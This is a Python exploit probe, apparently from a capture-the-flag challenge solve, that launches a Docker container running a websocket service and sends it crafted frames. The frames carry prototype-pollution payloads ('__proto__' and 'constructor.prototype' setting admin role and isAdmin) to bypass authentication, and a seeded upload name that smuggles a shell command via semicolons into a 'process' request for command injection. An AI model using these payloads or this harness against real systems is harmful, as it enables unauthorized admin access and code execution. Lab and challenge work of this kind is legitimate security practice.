#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import json
import os
import shutil
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "pp_whws_probe"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-pp-whws"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["config", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "direct_inner_whws_probe" / "runtime"
    for rel in ["config/uov_public.bin", "run/uov_private.json", "run/signer_secret"]:
        shutil.copy2(src / rel, RUNTIME / rel)
    seeded = RUNTIME / "uploads" / "whale" / "seed;printf COD08SEEDED>&4;.png"
    seeded.mkdir(parents=True)
    (seeded / "tiny.png").write_bytes(b"\x89PNG\r\n\x1a\nnotreally")
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_container():
    run(["docker", "rm", "-f", NAME])
    sh = """
set -euo pipefail
cp /work/solve/attempt-codex-03/whws_inner/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/solve/attempt-codex-08/pp_whws_probe/sock/whws.sock
PUBLIC_KEY_PATH=/app/config/uov_public.bin UPLOAD_DIR=/app/uploads WS_SOCKET_PATH=/work/solve/attempt-codex-08/pp_whws_probe/sock/whws.sock gosu whcms /tmp/whws_inner > /work/solve/attempt-codex-08/pp_whws_probe/inner.stdout 2> /work/solve/attempt-codex-08/pp_whws_probe/inner.stderr &
sleep 300
""".strip()
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(80):
        if (SOCKDIR / "whws.sock").exists():
            return proc
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("whws socket not ready")


def ws_raw(label, frames):
    fp = OUT / f"frames_{label}.jsonl"
    fp.write_text("\n".join(frames) + "\n")
    sh = (
        "SOCK_PATH=/work/solve/attempt-codex-08/pp_whws_probe/sock/whws.sock "
        f"FRAMES_JSONL=/work/solve/attempt-codex-08/pp_whws_probe/{fp.name} "
        "perl /work/solve/attempt-codex-03/inner_ws_client.pl"
    )
    got = run(["docker", "exec", NAME, "/bin/bash", "-lc", sh])
    events = []
    for line in got.stdout.splitlines():
        try:
            events.append(json.loads(line))
        except json.JSONDecodeError:
            events.append({"kind": "raw", "value": line})
    return {"label": label, "returncode": got.returncode, "stderr": got.stderr, "events": events}


def main():
    copy_runtime()
    proc = None
    result = {"tests": []}
    procname = "seed;printf COD08SEEDED>&4;.png"
    pp = '"__proto__":{"role":"admin","username":"whale","authenticated":true,"isAdmin":true}'
    ctor = '"constructor":{"prototype":{"role":"admin","username":"whale","authenticated":true,"isAdmin":true}}'
    cases = {
        "baseline_process_only": [f'{{"type":"process","name":"{procname}"}}'],
        "auth_pp_then_process": [f'{{"type":"auth",{pp}}}', f'{{"type":"process","name":"{procname}"}}'],
        "message_pp_then_process": [f'{{"type":"message","text":"hi",{pp}}}', f'{{"type":"process","name":"{procname}"}}'],
        "admin_pp_then_process": [f'{{"type":"admin",{pp}}}', f'{{"type":"process","name":"{procname}"}}'],
        "whale_pp_then_process": [f'{{"type":"whale",{pp}}}', f'{{"type":"process","name":"{procname}"}}'],
        "process_pp_inline": [f'{{"type":"process","name":"{procname}",{pp}}}'],
        "auth_ctor_then_process": [f'{{"type":"auth",{ctor}}}', f'{{"type":"process","name":"{procname}"}}'],
        "message_ctor_then_process": [f'{{"type":"message","text":"hi",{ctor}}}', f'{{"type":"process","name":"{procname}"}}'],
        "auth_own_fields_then_process": ['{"type":"auth","role":"admin","username":"whale","authenticated":true,"isAdmin":true}', f'{{"type":"process","name":"{procname}"}}'],
    }
    try:
        proc = start_container()
        for label, frames in cases.items():
            result["tests"].append(ws_raw(label, frames))
        time.sleep(1)
        result["inner_stdout"] = (OUT / "inner.stdout").read_text(errors="replace") if (OUT / "inner.stdout").exists() else ""
        result["inner_stderr"] = (OUT / "inner.stderr").read_text(errors="replace") if (OUT / "inner.stderr").exists() else ""
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    def payloads(t):
        out = []
        for ev in t["events"]:
            if ev.get("kind") == "recv":
                out.append(ev.get("value"))
        return out
    result["interesting"] = [
        {"label": t["label"], "payloads": payloads(t)}
        for t in result["tests"]
        if any("process" in p and "ok" in p and "true" in p for p in payloads(t))
    ]
    (OUT / "report.json").write_text(json.dumps(result, indent=2))
    print(json.dumps({
        "tests": len(result["tests"]),
        "interesting": result["interesting"],
        "recv_by_label": {t["label"]: payloads(t) for t in result["tests"]},
        "stderr_tail": result.get("inner_stderr", "")[-1200:],
    }, indent=2))


if __name__ == "__main__":
    main()
